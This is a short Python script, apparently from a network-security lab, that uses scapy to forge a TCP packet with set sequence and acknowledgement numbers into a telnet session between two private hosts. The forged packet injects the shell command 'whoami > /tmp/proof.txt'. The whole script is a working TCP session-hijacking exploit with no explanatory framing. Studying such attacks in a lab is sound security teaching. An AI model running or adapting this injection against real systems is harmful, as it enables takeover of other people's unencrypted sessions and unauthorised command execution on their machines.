#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.6", dst="10.9.0.7")
tcp = TCP(sport=50306, dport=23, flags="A", seq=4227434159, ack=900747636)
data = "whoami > /tmp/proof.txt\r"
pkt = ip/tcp/data
ls(pkt)
send(pkt, verbose=0)
